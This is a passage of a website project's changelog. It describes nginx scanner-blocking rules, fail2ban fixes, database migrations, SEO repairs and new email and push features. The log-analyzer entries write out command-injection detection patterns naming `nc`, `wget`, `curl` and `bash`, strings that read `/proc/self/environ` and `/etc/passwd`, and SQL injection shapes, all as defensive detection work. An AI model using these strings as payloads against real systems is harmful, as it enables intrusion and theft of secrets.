  uses `sourcemap: 'hidden'`, which still emits the maps for the upload and leaves the comment out. Dropped (`444`,
  logged to `scanner.log`): the Drupal paths `/node/<id>`, `/node/<id>.json`, `/core/modules/...` and `/user/login`,
  Magento `/pub/static`, Craft `/actions/users` and below and Joomla `/language/<locale>/*.xml`, all from one CMS sweep; each
  pattern is anchored to the path, so a search such as `/browse?q=user/login` still passes. `/apple-touch-icon-120x120.png`
  (11 requests from iPhones in the previous two weeks) and the 152x152 and 167x167 iPad sizes, each with its `-precomposed` name, now
  redirect to `/apple-touch-icon.png`, like the 240x240 sizes. Left alone: the `.well-known` discovery probes,
  `/app-ads.txt` (the apps show no ads), `/sellers.json`, `/dsrdelete.json`, and the bare `/blog`, `/cms`, `/news`,
  `/press`, `/site` and `/feedback` guesses. Web bumped to `3.4.74`; root to `2.6.176`.
- Migration 024 deletes `law_relations` rows whose child or parent law no longer exists. The table declares cascading
  foreign keys, but SQLite's own default is off, so a connection enforces them only if its driver or the caller turns
  them on: better-sqlite3 (the API) does, the `sqlite3` CLI does not. Scripts such as `review-laws.ts` delete laws
  through the CLI, as can a manual session, so a law deleted there leaves its relation rows behind (production held 5:
  three `COROLLARY_OF` and two `COMMENT_ON`). Reads that join `laws` never showed them, but the corollary rules read
  `law_relations` alone, so a `COROLLARY_OF` orphan could make a surviving law count as a corollary or as having
  corollaries, count toward a parent's limit of five, and withhold the split offer from an in-review law. The two
  `COMMENT_ON` rows were never read by the API and are removed only for tidiness. The migration is safe to run twice,
  and relations between laws that exist (any status, duplicates included) are untouched. Backend bumped to `2.3.80`;
  root to `2.6.178`.
- The migration runner no longer reports a write error in place of what happened to `sqlite3`. When `sqlite3` stops
  before it has read all of its input, writing the migration to it fails with `EPIPE`, which Node reports as a spawn
  error, but only if `sqlite3` had stopped before the write finished. `failureReason` in
  `backend/scripts/migration-runner.ts` put that first, so the message read `spawnSync sqlite3 EPIPE` instead of
  `sqlite3 was stopped by SIGKILL` or `sqlite3 exited with status N`, depending on the timing. The order is now:
  sqlite3's own error, a spawn error that is a real cause (not installed, output over the buffer limit), the signal,
  the exit status; `EPIPE` stays on the error's `cause` and is never the message. An exit 0 that left part of the
  migration unread is now a failure (it was reported as applied), and is reported as such. This was the cause of the
  intermittent `migration-runner.test.ts` failure ("reports the signal when sqlite3 is killed, and records nothing")
  that failed CI twice and passed on re-run; new tests use a migration larger than the pipe buffer so the `EPIPE`
  always happens and the report never depends on timing. Backend bumped to `2.3.78`; root to `2.6.175`.
- Daily 404 report of 10 November 2026: more scanner probes are dropped and two sitemap-index guesses are redirected.
  Dropped (`444`, logged to `scanner.log`): Cisco ASA login probes (`/+CSCOE+/logon.html`, `/+CSCOT+/...`),
  `/eventmanager`, `/server-status`, `/server-info`, `/debug/vars`, `/solr/...`, Joomla component assets
  (`/media/com_*/`, `/components/com_*/`) and `.sqlite`, `.sqlite3` and `.db` files. Each pattern is anchored to the
  path, so a search such as `/browse?q=solr/admin` still passes. `/sitemap_index.xml` and `/sitemap-index.xml` now
  redirect to `/sitemap.xml`, like `/sitemaps.xml`. Web bumped to `3.4.71`; root to `2.6.169`.
- The production deploy prerenders the site from a sanitized, freshly migrated copy of the production database (see
  the entry above) instead of from a database built from the archive. The two number and publish laws differently, so on 9 November 2026 every sampled law page (75 of 75)
  described a different law from the one `/api/v1/laws/<id>` returns for the same ID, 38 law pages in the sitemap
  were for laws the API no longer has (Search Console's soft 404s), and 26 laws in the API (IDs 2466 to 2516) had no
  page or sitemap entry. Pull-request CI keeps its seeded local-API build.
  - The build's API requests (`web/scripts/ssg.ts`, `fetchWithRetry`) now have a 30 second deadline that also covers reading the body, and one retry after two
    seconds on a network error, a timeout, a 429 or a 5xx. Other 4xx answers are not retried. A network failure or
    timeout that persists stops the build with the URL, the cause and the attempt count, and a 429 or 5xx that
    persists stops it with the HTTP status (the log line before it names the URL and the start of the answer's body;
    a 200 that is not JSON is reported with its first 200 characters). The build runs before the upload step, so a
    failed build leaves the live site untouched. Each category page also has to agree with itself now: the category
    list's law count and the first page's total (both count every category a law is in) must match, so an API that
    ignores the category filter stops the build instead of publishing a category page with the wrong laws.
  - `scripts/deploy-workflow.test.ts` (also run by the Lockfile sync workflow) checks the order of the build and upload
    steps. `fetchAllCategories` takes a base URL like the other API readers.
  - Search Console still needs two steps once this is live: resubmit `sitemap.xml`, then press "Validate fix" on the
    "Soft 404" issue.

  Web bumped to `3.4.69`; root to `2.6.161`.
- Fixes for problems behind Search Console's page-indexing report of 9 November 2026. The largest one, static law
  pages that describe a different law from the one the API serves for the same ID, is fixed by the entry above:
  - A law page that the backend renders itself (a law published after the last build, such as `/law/2513`)
    declared `https://murphys-laws.com/law/2513/` as its canonical, `og:url`, `twitter:url` and JSON-LD `url` and
    `@id`. nginx redirects the trailing-slash form back to `/law/2513`, so the canonical pointed at a redirect. The
    URL no longer ends in a slash.
  - A prerendered law page whose law the API no longer has (38 of them were in the sitemap, for example `/law/1719`)
    stayed `index, follow` and showed its "not found" state only after JavaScript ran, which Google reports as a
    soft 404. The page is now marked `noindex, follow` when the API answers 404, unless the user has already left it.
    The tag is set by JavaScript, so Google drops the page once it renders it again (Search Console will then list
    it as "Excluded by noindex"). A timeout, a 5xx or a network failure
    does not, so a law that exists is never de-indexed because the API was slow while Googlebot rendered it, and a
    retry that finds the law makes the page indexable again.
  - The site build (`web/scripts/ssg.ts`) logged a warning and carried on with **no law pages and no law URLs in
    the sitemap** when the law list could not be read, and it accepted a partial or repeated list. It now stops
    when the API errors, returns nothing, returns a different number of laws than its own total, returns the same
    law twice, or reports a different total halfway through the paging. It also reads the list sorted by
    `created_at`, which votes do not change (the API breaks ties by ID), so paging is stable, and puts it back into
    the order the default listing used. The first page of laws that the browse and category pages show stops the
    build on an API failure or an empty page with a positive total, instead of publishing pages with no laws on
    them. The build also stops when the browse total does not match the full list, or when a law is in a category
    the category API does not list (such a law would be prerendered yet linked from no list page).
  - The 25 laws with an editorial annotation were looked up by hardcoded ID (`2, 4, 8, ...`). Those are the IDs a
    database built from the archive gives them; production gives them IDs between 2381 and 2470. Migration 016 names
    them by slug, which the API list does not carry, so the build now finds them by title. The one that carries the
    annotation wins when another law shares a title, so the same build works against either database. A reviewed law
    that is missing, or whose title is annotated on more than one law, still stops the build.
  - `/index.htm`, the old site's home page, redirects to `/` instead of returning 404.
  - The JSON API is served with `X-Robots-Tag: noindex`. robots.txt gives Googlebot its own group that does not
    disallow `/api/` (the `*` group does, and the pages call the API while rendering), so Google crawled the API as
    pages: `/api/v1/laws`, `/api/v1/categories` and both feeds are listed as "crawled, currently not indexed",
    `/api/v1`, `/api/v1/` and `/api/v1/health` as "not found", and the `www` RSS feed as a duplicate. The header
    keeps them out of the index without stopping the fetch. The OG image location keeps its own headers.

  Backend bumped to `2.3.66`; web to `3.4.66`; root to `2.6.158`.
- Old `/murphy/*` pages no longer redirect to the home page, which Google reports as a soft 404 (19 of the 60 soft
  404s, 19 of the 33 "not found" and 15 of the 115 "crawled, currently not indexed" in the 9 November 2026
  Search Console exports were `/murphy/*` URLs):
  - Each legacy page that has a current equivalent now has an exact `location = /murphy/<file>` redirect (written
    for the path without its query string, with the file's exact case): 34 redirects to 31 category pages, 28 of the redirects new (for example
    `murphy-golf.html` to `/category/murphys-golf-laws`, `murphy-EMT.htm` to `/category/murphys-emt-laws`; they
    include the `.html` forms of `murphy-cas` and `murphy-cars` and the extensionless `murphy-laws`, a truncated
    backlink), plus `life-by-murphys-law.html` ("Real Life Example" in the old menu) to `/examples` and `about.html` to `/about`.
    The file names come from the Search Console exports and the old site's menu in the Internet Archive.
  - `/murphy/murphy-true.html` was redirected to `/examples`, but it is the old "Murphy's laws origin" page (the
    Desert Wings article on Edwards Air Force Base). It now goes to `/origin-story`.
  - Every other URL under `/murphy/` (`links.html`, `murphy-original.html`, scripts, images, and bad backlinks such as
    `murphy-true.html:D`, `murphy-true.htmlkd`, `murphy-laws.html` followed by a space, `murphy-` and `murphy`)
    answers `410 Gone` instead of redirecting home, with the site's own 404 page as the body (`error_page 404 410
    /404.html`; without it nginx sends its bare built-in 410 page). For pages that will not come back, 410 is at least as
    strong a removal signal as 404, and it never looks like a soft 404. `^~` still keeps regex locations from taking these paths.
  - `/murphy` and `/murphy/` (the old section index, which other sites may still link to; neither is in the
    Search Console exports) still redirect to `/`, and move to 410 if they show up as soft 404s later; the
    trailing-slash rewrite turns `/murphy/` into `/murphy` first, and `/murphy/murphy-laws.html/` takes two hops
    to the category. None of these URLs match the scanner maps, so none is dropped or counted by fail2ban.
  - The daily report's "Top 404 URLs" counts only status 404, so `/murphy/*` hits now appear as 410 and drop out of it, which is
    intended: the 410 is the settled answer for those URLs.
  - Tests in `nginx-scanner-defense.test.ts` pin the table of redirects (and fail when nginx.conf has one that the
    table lacks), check that every target is a real category (from `shared/data`, after nginx's slug renames) or
    content page, and cover the 410, the garbage URLs, the scanner maps, robots.txt and the sitemap builder.

  Root bumped to `2.6.159`.
- Law pages no longer show email addresses. Contact details belong in `attributions.contact_value`, which no public
  endpoint serves, but they had leaked into what the pages and the API show: 23 laws built from the archive and 25
  in production (an earlier scan counted 66 and 69 pages, which include the lists that link to these laws and one
  false positive, `mother@#?!&*`). Three shapes:
  - An attribution name that was an address, from a link such as `[name@aol.com](http://name@aol.com)` or
    `[name@aol.com](mailto:name@aol.com)` (23 attributions in production, for example `Eppeguy@aol.com`). In the
    archive build the address was also part of the law text (`Sent by Karacourt@aol.com.`).
  - A `[Name](mailto:...)` link that an older import had cut inside the address. Law 1264's title ended
    `Sent [by Takura Razemba](mailto` and its text was `tamzanzw@yahoo.com).`; law 892's note was
    `and [getalife](mailto:getalife1@webtv` and its text ended with the tail `net).`. The build's privacy check only
    looked for `mailto:`. It failed a build from production data on the three pages that list law 1264 only by
    accident: the law card's `aria-label` joins the title and text with a colon, which turned `(mailto` and
    `tamzanzw@...` into `mailto:`.
  - The parser (`backend/scripts/build-sqlite.ts`) now masks an address used as link text (`Anonymous`, the label
    `sanitizeDisplayName` already uses), records a `http://name@host.tld` target as an email contact (one without a dotted host, or with a path, stays a link), drops a leading
    `by` from an attribution name, and removes the target of a truncated `[Name](mailto...` link at the end of a
    text (the link text stays), a leftover `mailto:` target and any bare address. The address stays in
    `contact_value`.
  - Migration `022_strip_law_contact_details.sql` cleans the production rows by content, not by ID (production IDs
    differ from the archive's), with `GLOB` and string functions only. Names that are addresses become `Anonymous`
    (the address stays in `contact_value`). A cut title whose text is only the rest of the address moves its
    sentence to the text, the title becomes `NULL` and the submitter's attribution is added when the law has none.
    A broken note becomes `and getalife` and the stray `net).` tail is removed (only from a text without a
    parenthesis). A note that still holds a contact detail is set to `NULL`, and a published law whose title or text
    still does goes back to `in_review` instead of staying public; none of the 2,453 production laws should.
    `GLOB` cannot say that a domain has no space in it, so it is a deliberate superset, and a false positive costs a
    moderator a look. The migration is idempotent, wrapped in one transaction, and its updates go through the
    search-index triggers from migration 019. The deploy builds the site from a copy of the production
    database that it migrates first (see the entry above), so the build already sees the cleaned rows.
  - The build's privacy check (`validateGeneratedPage` in `web/scripts/ssg.ts`) now rejects `mailto` without the
    colon and an email address in any law or category page, so a leak stops the build. Pattern: letters, digits and
    `._%+-` before the `@`, a dotted domain ending in a letters-only label that is not a file extension, so
    `logo@2x.png`, JSON-LD `@context` and `mother@#?!&*` do not count. The archive build passes it (0 addresses in
    2,465 law pages).
  Backend bumped to `2.3.67`; web to `3.4.70`; root to `2.6.162`.
- The daily report's command injection count (28,131 in the 9 November report) was not real. Six of the ten
  patterns in `backend/scripts/log-analyzer.sh` began with an unescaped `|` (`|cat`, `|nc`, `|wget`, `|curl`,
  `|bash`, `|sh`). Run through `grep -E`, that is "empty or cat", which GNU grep matches on every line, so each
  request was counted once per pattern and the sample list was the first two log lines six times over, followed by
  two `&category_id=` lines. `&cat` also matched the site's own `&category_id=` API calls, and the old `$(cat`
  pattern could never match (its `$` was an anchor), so subshell attempts were never counted at all. The patterns
  now escape the pipe, match each shell metacharacter literally and URL-encoded (`%7C`, `%26`, `%3B`, `%60`,
  `%24%28`), and accept `+`, `%20`, `%09`, `%0a` and `%0d` as spaces after it. After `|`, backtick and `$(` the
  command must end at a word boundary. After `&` and `;` it must not be followed by a letter, digit, `_`, `=` or
  `&`, so `&category_id=23` and `&cat=5` stay out of the count while `;cat</proc/self/environ` and
  `;cat${IFS}/etc/passwd` are counted, and literal whitespace is not accepted there, because a semicolon, a space
  and `CAT` appear together in User-Agents such as `(Linux; Android 11; CAT S62 Pro)`. A script test
  (`backend/tests/scripts/log-analyzer.test.ts`) runs the real script against a log of ordinary traffic modelled on
  the 9 November lines and 23 attack shapes, pins the exact count and sample, and, where bash 4 and `jq` exist (CI),
  checks the `--format json` path that the daily report uses. The script's last step, which prunes old reports with
  `find /tmp`, now stays at the top of `/tmp` (`-maxdepth 1`), so an unreadable directory there (CI runners have
  `systemd-private-*`) no longer makes the whole script exit 1, and the test points that step at its sandbox.
  Backend bumped to `2.3.64`; root to `2.6.156`.
- The daily report's security scans (`backend/scripts/log-analyzer.sh`) now count today's requests, once each. They
  read the whole access log, so the counts covered whatever the log retained; every nginx access-log count,
  sample and IP, including the JSON `securityFindings` and `summary`, now comes from lines whose timestamp starts
  with today's `[dd/Mon/yyyy:`, so a bare date in a URL, referrer or User-Agent does not pull in another day.
- A line that matched several patterns was counted once per pattern. Each category now runs one scan with its
  patterns joined into one alternation, so a request counts once per category, and the grand total counts a
  request that matches two categories once (the text summary says so when the categories add up to more than the
  total). The sample lines and attacking IPs use the same patterns and date filter as the count.
- The SQL patterns matched anywhere in the line, including the referrer and User-Agent, with `.*` spanning
  unrelated text, so `update`, `set`, `delete` and `from` in a browser string, `q=update settings` or `q=order+1=1`
  counted as an attack. All four scans now look at the request field only, and each SQL pattern names a whole
  attack shape (for example `union select`, `select ... from ... where`, `insert into ... values`,
  `update x set y=`, with or without spaces around the `=`, `drop table`, `xp_cmdshell`, and `or`/`and` tautologies such as `or 1=1` and `or '1'='1`),
  with spaces, `+`, `%20`, `%09`, `%0a` and `/**/` accepted between the words. The bare `--` pattern never matched
  anything, because `grep -iE "--"` ends option parsing and takes the log path as its pattern; a double hyphen now
  counts as a SQL comment only after a quote, `;` or `)`, plain or as `%2D%2D`. `document.cookie` no longer
  matches any character for the dot, and the traversal pattern `\.\.\/` no longer makes GNU grep 3.8 warn about a
  stray backslash.
- On macOS, where bash is 3.2 and `wc` pads its output, the JSON report no longer uses `mapfile` and the request
  total no longer carries leading spaces. `LOG_ANALYZER_DATE` (`dd/Mon/yyyy`) now analyses another day of the
  access log, such as yesterday's to rerun a report. `backend/tests/scripts/log-analyzer.test.ts` uses it to pin
  "today", covers a multi-day log, a line that matches several patterns, the `--` and word-boundary cases,
  and keywords in the referrer and User-Agent, and runs its JSON tests wherever `jq` exists instead of only on
  bash 4. Backend bumped to `2.3.65`; root to `2.6.157`.
- CI no longer fails a whole job when a download from an outside host fails. On 2026-11-09 GitHub Releases answered
  504 for the prebuilt `canvas` binary, so `npm ci` fell back to a compile the runner cannot do, and the Web,
  Backend, MCP, SDK and CodeQL jobs failed on changes that touched none of that. Every `npm ci` that can fetch a
  native binary now tries up to three times with a pause between tries: the CI workflows, CodeQL, the MCP registry
  publish and the deploy's runner-side install go through a small composite action, `.github/actions/npm-ci`, and
  the backend install on the production server, which a composite action cannot reach, has the same loop inline.
  The Android builds in CI and CodeQL first fetch the Gradle distribution through a second composite action,
  `.github/actions/gradle-distribution`, because the wrapper gives up after 10 seconds. Only those two downloads
  are retried: the Maven and Google artifacts the Android build fetches, and the Rollup `npm install` steps, still
  run once, and a failing build or test still fails on its first run. A permanent failure such as an out-of-sync
  lockfile is retried too, which adds about a minute before the job fails with npm's own error. A script test
  (`scripts/npm-ci-action.test.ts`) now runs both actions' scripts against a fake `npm` and `gradlew` (three tries,
  waits of 20 and 40 seconds, none after the last, a failing exit when all fail), parses every workflow to fail if
  an `npm ci` that runs install scripts is left without the retry, and checks that each local action a workflow uses
  exists and that every input it passes is declared. Those script tests, and the CodeQL workflow test, now run in
  the Lockfile sync workflow on every pull request. Root bumped to `2.6.155`.
- Triaged the 404s from the 9 November daily report. Probes for `/wallet/...`, `/build/manifest.json` and
  `/ipfs/...` are now dropped as scanner paths. `/security.txt` redirects to `/.well-known/security.txt`, and
  the sized `/apple-touch-icon-240x240.png` and `-precomposed` names redirect to `/apple-touch-icon.png`.
  The structured-data logo on five pages pointed at `/favicon-512x512.png`, a file that was never published
  (Googlebot-Image kept asking for it); it now points at `/android-chrome-512x512.png`, the old URL redirects
  there, and a test checks that every image URL built from `SITE_URL` or `baseUrl` (folders included) exists in `web/public`.
  The probe patterns also match `/ipfs` without a slash and any query string.
  The old Yahoo "Pick of the Week" badge that legacy pages still link to is served again at `/img/pick_of_the_week.gif`. Web bumped to
  `3.4.65`; root to `2.6.153`.
- The disaster-recovery runbook and the monitoring deploy guide told a reader to copy
  `config/nginx-rate-limiting.conf` and `config/nginx-murphys-laws-enhanced.conf`. Neither is at the repository root
  (both are under `backend/config/`), and the enhanced config has no scanner defense and no `scanner.log`, so
  following the old steps would have either failed or replaced the live site config with one that leaves the
  scanner jail with nothing to read. Both guides now install the root `nginx.conf`, the file the droplet actually
  runs. The recovery steps now update DNS and then issue the certificate before installing it, because that file
  points at the certificate and `nginx -t` fails until it exists, and the certificate needs the names to resolve
  to the new droplet. Both guides name the PM2 config at `backend/ecosystem.config.cjs`, where the file is (installing the Node it points at on a fresh droplet is still open, in `TODO.md`). The recovery steps also open `/root` and the checkout to the nginx worker, which the droplet has and a fresh Ubuntu does not, and check for a 200 rather than a 403. The monitoring
  guide no longer promises rate limiting, 429 responses and security headers that the live config does not have;
  it checks the scanner defense instead. A new test checks that every repository file that a runbook `cp` or `scp`
  line copies is tracked by git, and Web CI now also runs when `shared/docs/**` changes, so a runbook edit gets that check. Web bumped
  to `3.4.64`; root to `2.6.152`.
- The daily report's "Fail2ban Currently Banned" and "Fail2ban Total Bans" figures read only the `sshd` jail, so
  bans from the `nginx-scanner` jail could never appear, and nothing said when that jail was down. They now sum
  both jails and show the split, such as `2 (SSH 0, scanners 2)`, under the same labels. A jail that cannot be
  read gets its own warning row ("Fail2ban scanners jail: unavailable - see the daily-report log") and a line in
  the daily-report log with the reason, instead of dropping out; each read times out after 10 seconds. When
  fail2ban is not running at all, no ban lines appear, as before. The text report from `vulnerability-scanner.sh`
  (not the daily email) lists each jail on its own line in its FAIL2BAN STATUS block, with "not running or
  unreadable" for one it cannot read. Backend bumped to `2.3.63`; root to `2.6.151`.
- The `nginx-scanner` fail2ban jail never banned anyone. Debian and Ubuntu ship `backend = systemd` as the default
  for every jail (`jail.d/defaults-debian.conf`), and a systemd jail reads the journal and ignores `logpath`. On
  the droplet the jail showed journal matches instead of a file list and counted no failures, while `scanner.log`
  held about 600 `444` lines (as of 2026-11-08) that its filter matches. The jail now sets `backend = auto`, so
  the drops from the scanner defense count as strikes (5 in 10 minutes, banned on ports 80 and 443 for 24
  hours). Tests pin that the `[nginx-scanner]` section sets a file backend exactly once, watches the log nginx
  writes, and uses the filter on the web ports. Existing installs need `backend = auto` added to
  `/etc/fail2ban/jail.d/nginx-scanner.local` and a `sudo fail2ban-client reload`. The disaster-recovery steps now
  install the scanner jail, and the monitoring doc checks it. Web bumped to `3.4.63`; root to `2.6.150`.
- The `nginx-scanner` fail2ban jail's header comment said a false positive bans an address "from SSH and HTTP".
  The jail only sets `port = http,https`, so a ban blocks the website for 24 hours and leaves SSH alone; the
  comment now says that, that a ban does not affect the separate `sshd` jail, that installing the file enables the
  jail, and how to lift a ban. No behaviour change. Root bumped to `2.6.149`.
- Handled more of the daily report. nginx now drops a `POST /` with a 444, so the bots that post to the home
  page dozens of times a day (about 1,000 in 15 days from many addresses, per the production access logs) are
  logged to `scanner.log` and counted by fail2ban instead of getting a 405. The match is exactly `POST /` with
  no query string, so `GET`, `HEAD` and every POST to `/api` or `/subscription/*` are unchanged; nothing in the
  site posts to `/`. `/users/sign_in` and `/users/sign_up`
  (GitLab and Rails sign-in guesses) are dropped like the other guessed account paths. Bare `/murphy` now
  redirects home: the trailing-slash rewrite turned old `/murphy/` backlinks into `/murphy`, which had no
  page, so those links now take two hops (`/murphy/` to `/murphy` to the home page). The MCPCensus crawler's
  weekly probes for MCP discovery files (`/mcp`, `/.well-known/mcp*`, `/AGENTS.md` and others, seen in the
  production logs) are left as 404s, which is correct because the MCP server is a stdio npm package (see
  `mcp/server.json`), not a hosted endpoint. Web bumped to `3.4.61`; root to `2.6.147`.
- Cleared the rest of the daily report's 404s. `/img/pvtmurphy.gif`, the Pvt. Murphy's Law banner from the old
  site, is now served. Bing's `/sitemaps.xml` redirects to `/sitemap.xml` and the guessed `/favicon.png` to
  `/favicon-32x32.png`, like the existing `apple-touch-icon-precomposed.png` redirect. nginx now drops with a
  444 (so fail2ban counts it) SonicWall `/api/sonicos/...`, CrushFTP `/WebInterface`, a bare `/wp`, any
  `/health/...` probe such as `/health/liveliness` (the pattern only matched `/health` and `/health/`), and the
  `rawgrab` scanner by user agent. `/sellers.json` is left alone: a 404 is the right answer for a file the site
  does not have. (`POST /` was still a 405 at this point; the entry above drops it.) Web bumped to `3.4.60`;
  root to `2.6.146`.
- A well-formed plain HTTP request sent to the TLS port (443) no longer shows up as a `400` on
  `GET /favicon.ico` in the daily report. nginx raises error 497 for it and answered "400 The plain HTTP request was sent to HTTPS
  port" into the main access log; real browsers never do this, scanners do (a forged Firefox 65 user agent from
  neighboring addresses). Both TLS server blocks now drop it without a response and log it to `scanner.log` as
  a `444`, like the other scanner hits, so it counts toward the existing fail2ban jail (5 strikes in 10 minutes,
  banned for a day). Port 80 still redirects to HTTPS and normal HTTPS requests are unchanged. A test requires the
  rule in every server block that listens for TLS and checks that the fail2ban filter counts the new log line.
  A malformed request (HTTP/1.1 without a Host header, say) is rejected before error 497 and still gets a plain 400.
  Web bumped to `3.4.59`; root to `2.6.145`.

### Added

- `llms.txt`, `llms-full.txt` and `mcp/README.md` now say the MCP server is stdio-only: it runs locally from
  `npx`, there is no hosted or remote MCP endpoint (nothing is served at `/mcp` or `/.well-known/mcp`), and an
  agent that cannot run local processes should use the REST API. The Registry name
  `com.murphys-laws/murphys-laws` and a link to its Registry entry are given too. The Registry's `server.json`
  already declares the stdio transport, but crawlers that read only `llms.txt` cannot see it, and MCP server
  cards describe remote servers only ([SEP-2127](https://modelcontextprotocol.io/seps/2127-mcp-server-cards)),
  so there was nowhere to say it where they look. The MCPCensus crawler
  ([documentation](https://www.radixia.ai/census/crawler)) fetches `llms.txt` and `llms-full.txt` and then
  probes `/mcp` and `/.well-known/mcp*`, as the production access logs show. A test pins that nginx and
  `web/public` serve nothing at those paths and that the three files keep saying so, so they get updated if a
  remote endpoint is ever added. Web bumped to `3.4.62`; root to `2.6.148`.
- `/.well-known/security.txt` (RFC 9116) now answers with the GitHub private reporting link from `SECURITY.md`,
  so scanners and researchers looking for a security contact find one instead of a 404. It is served as UTF-8 text, as RFC 9116 requires. Its `Expires` date is
  2027-11-06 and must be renewed before then; a test fails 30 days before it passes, and `TODO.md` tracks it. nginx also drops the Jenkins `/crumbIssuer` probe, the
  `/code/blocks/exec/*` and `/run` code-execution probes (with or without `/api/v1/`), and the root `/health` and
  `/version` fingerprinting requests with a 444 for fail2ban; the real health check is `/api/health`.
  Web bumped to `3.4.58`; root to `2.6.144`.
- `/img/10001844.gif`, the Peter's Laws poster image from the old site, is now served. Facebook's link crawler
  kept requesting it and getting a 404. Web bumped to `3.4.56`; root to `2.6.142`.
- BreadcrumbList structured data on the calculator pages and every content page (about, privacy, terms, origin
  story, contact, examples and its subpages, the long-form articles, and the curated lists), in both the prerendered
  HTML and the client-side route rendering. Names and URLs are absolute and match the page titles.
  Web bumped to `3.4.53`; root to `2.6.139`.
- nginx now redirects `/about-us` to `/about` and `/contact-us` to `/contact` (301). A research crawler
  requested both each day and got a 404 from the daily report. Web bumped to `3.4.51`; root to `2.6.137`.
- Floating "Back to top" button on long pages (browse, categories and the rest). It appears after 600 px of scroll,
  is a real 44 px `<button>` with an `aria-label` and a visible focus ring, scrolls smoothly unless
  `prefers-reduced-motion` is set, supports high-contrast and forced-colors modes, hides while the install prompt or
  update toast is showing, is not mounted on Kindle, and is hidden in print. Web bumped to `3.4.55`; root to `2.6.141`.

### Changed

- nginx now drops guessed-path sweeps with a 444 and logs them to the scanner log for fail2ban: signup and
  account forms (`/account/create`, `/auth/signup`, `/create-account`, `/email-signup`, `/footer-signup`,
  `/contact-form`), generic company-site pages (`/company`, `/services`, `/team`, `/products`, `/vpn`, and the
  German and Spanish variants), and the `/api/usage/stats` probe (with or without a trailing slash) and any `/v1/auth/*` path. They came from two single-IP
  sweeps and no page or endpoint here uses those names. Web bumped to `3.4.57`; root to `2.6.143`.
- Rewrote the Sod's Law and Buttered Toast calculator meta descriptions with specific value propositions (150 to 160
  characters, unique per page, matching each calculator's real inputs). They now come from one
  `CALCULATOR_META_DESCRIPTIONS` constant in `web/src/utils/constants.ts` that feeds the prerendered meta,
  `og:description`, `twitter:description` and `WebApplication` JSON-LD, the runtime `updatePageMetadata` calls, and
  the client JSON-LD, so hydration no longer swaps in different wording. The SSG output validation fails the build
  if the three description tags drift from it. Web bumped to `3.4.55`; root to `2.6.141`.
- Redesigned the Share menu so it fits without scrolling: a "Share to" row of social icons (X, Facebook,
  LinkedIn, Reddit, WhatsApp, Email) comes first, then Copy link, Copy text, Save as image, Copy embed code and, on
  browsers that support it, Share with your device. Action rows use plain gray icons and 44px targets; only the
  social icons keep brand colors. Web bumped to `3.4.50`; root to `2.6.136`.
- The daily Law of the Day email and the subscription confirmation email now look like Murphy's Law Archive: the
  site header (the "M" badge, wordmark and tagline), the site colours and type, the law as large quote-style text
  with its category and attribution when it has them, a real "Read, vote and share" or "Confirm and start the
  daily email" button, and a clearly visible Unsubscribe link in the footer. Both use a shared 600px table layout
  (`shared/modules/email-layout.ts`) that holds up on a phone and has dark-mode styles, and both still send a
  plain-text alternative; the `List-Unsubscribe` headers are unchanged. Email clients ignore stylesheets, so the
  colors are generated from `web/styles/partials/variables.css` into `shared/modules/email-tokens.generated.ts`
  (`npm run design:export:email`; `design:check` fails when it drifts). Inline styles are confined to
  `email-layout.ts`, the only new entry in the design conformance allowlist. Backend bumped to `2.3.62`; root to
  `2.6.135`.
- The daily email confirm and unsubscribe pages (confirm prompt, subscribed, unsubscribed, link not recognized) now look
  like part of the site: the site header and wordmark, a centred card, the standard primary button and link styles,
  the utility footer, light and dark themes, a visible keyboard focus ring, and a phone layout. They load
  `variables.css` and a new `web/public/styles/subscription-pages.css` from the web build, with no inline styles,
  and still work with no JavaScript (the buttons are form posts). `noindex` and `Cache-Control: no-store` are
  unchanged. Web bumped to `3.4.49`; backend to `2.3.61`; root to `2.6.133`.
- The Deploy to Production workflow can now be started by hand (`workflow_dispatch`), so changed repository
  secrets such as the SMTP settings can reach the server without an unrelated merge. A manual run does nothing
  unless it starts from `main`, and it skips the daily email template smoke test, which compares against the
  previous push. Root bumped to `2.6.132`.
- Every law page is now linked from other pages in the static HTML. Before, 1,561 of 2,465 law pages (63%) had no
  internal link pointing at them, so search engines could only find them through `sitemap.xml`, and most of the
  rest had one to three. "Related laws" used to be the first three laws of the category for every law in it, so
  only those few laws received links. It now follows the category as a ring (the next law, and the laws one and two
  strides further on), which gives each law exactly three inbound links and any law within a few hops. Category
  pages list every law of the category as links (the first page stays as cards), and Browse lists the laws that have
  no category. After the change no law page is unlinked and the minimum is one inbound link (median four).
  `npm run seo:audit` now fails the build when a law page has no internal link pointing to it. Web bumped to
  `3.4.48`; root to `2.6.131`.

### Added

- Daily Law of the Day browser notification (Web Push). The home page signup card has a "Notify me in this browser"
  button where the browser supports push; the service worker shows the notification and opens the law when it is
  clicked. New `push_subscriptions` table (migration 021), `GET /api/v1/push/public-key`,
  `POST` and `DELETE /api/v1/push/subscriptions`, and a `npm run push:daily` cron job that records each send,
  deletes subscriptions the push service reports gone (404, 410), and sends nothing until `VAPID_PUBLIC_KEY`,
  `VAPID_PRIVATE_KEY` and `VAPID_SUBJECT` are set (`.env.example`, `shared/docs/DEPLOYMENT.md`). Subscription
  endpoints are limited to the real push services (FCM, Mozilla, Apple, Windows), so the job cannot be aimed at an
  arbitrary URL. Adds the `web-push` dependency. The privacy policy describes the stored data. Web bumped to
  `3.4.47`; backend to `2.3.60`; root to `2.6.130`; iOS to `1.2.12 (28)`; Android to `1.2.13 (20)`.

### Added

- Daily Law of the Day email. Visitors subscribe from the home page, confirm from the first email (double
  opt-in), and get the day's law each morning with an unsubscribe link and one-click `List-Unsubscribe` headers.
  New `email_subscriptions` table (migration 020), `POST /api/v1/subscriptions`, `/subscription/confirm` and
  `/subscription/unsubscribe` pages (nginx and the service worker pass them through), and a
  `npm run email:daily` job for cron (see `shared/docs/DEPLOYMENT.md`). Confirmation emails are rate limited
  per client and per address, and the daily send is recorded per subscriber so a re-run never mails anyone
  twice. Confirm and unsubscribe links only show a button; the POST does the change, so mail scanners cannot
  opt anyone in or out, and an old confirmation email cannot undo an unsubscribe. `npm run deploy` now runs the
  database migrations before restarting the API. The privacy policy describes the stored data. Web bumped to `3.4.46`; backend to `2.3.59`; root to
  `2.6.129`; iOS to `1.2.11 (27)`; Android to `1.2.12 (19)`.

- The 404 page is funny again and no longer looks like a modal. Unknown URLs now get a generated
  `404.html` inside the full site shell, with a large 404, a rotating Murphy-style line, and a few
  suggested laws, in the standard empty-state card. The in-app 404 view uses the same markup and lines.
  Web bumped to `3.4.42`; root to `2.6.125`.

### Added

